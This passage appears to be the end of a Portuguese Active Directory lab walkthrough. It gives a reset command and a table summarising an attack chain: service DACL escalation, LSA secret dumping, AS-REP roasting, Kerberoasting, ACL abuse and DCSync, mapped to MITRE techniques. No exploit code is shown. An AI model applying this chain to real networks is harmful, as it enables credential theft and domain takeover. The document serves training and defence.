> **Repetir o lab do zero.** A caminhada altera senhas, grupos, ACLs e o `sync.ps1`. Para resetar, na
> máquina onde você subiu o lab: `./lab.sh reset`.

---

## Resumo

| Etapa | Primitiva abusada | Técnica (MITRE) | Resultado |
|---|---|---|---|
| 1. Recon | Enumeração local do WS01 | T1046 / T1087 | Nomes do domínio + serviço fraco localizado |
| 2. Elevação local | DACL fraca do serviço `LabUpdater` | T1543.003 | Administrador local / SYSTEM no WS01 |
| 3. Dump | LSA secret `_SC_LabAgent` | T1003.004 | Credencial de conta de serviço de domínio |
| 4. Validação | `net use` / bind LDAP | Não se aplica | Credencial de domínio confirmada |
| 5. AS-REP | Sem pré-autenticação Kerberos | T1558.004 | 2ª credencial de domínio |
| 6. BloodHound | Coleta do grafo | T1087.002 | Mapa das ACLs e seus limites |
| A1–A3 | GenericWrite / WriteOwner / ForceChangePassword | T1098 | Controle de `larissa.ferreira` |
| A4 | Credencial em compartilhamento (fora do grafo) | T1552.001 | Credencial de `beatriz.dias` |
| A5–A6 | GenericAll + replicação | T1003.006 (DCSync) | Domain Admin → CSV |
| B1 | Kerberoasting | T1558.003 | Credencial de `sofia.silva` |
| B2–B3 | WriteDacl + ForceChangePassword | T1098 | Controle de `otavio.costa` |
| B4–B5 | Script gravável + tarefa como DA (fora do grafo) | T1053.005 / T1098 | Conta promovida a DA → CSV |

**O que o exercício mostra.** Não há uma CVE específica nesses caminhos. O acesso depende de
configurações frágeis: permissões amplas, senhas fracas, uma credencial em arquivo e um script
editável executado por uma conta privilegiada. O BloodHound ajuda a seguir as permissões do AD,
mas não mostra a senha guardada no compartilhamento nem a relação entre o script e a tarefa
agendada. Um caminho vazio no grafo, portanto, não encerra a investigação.
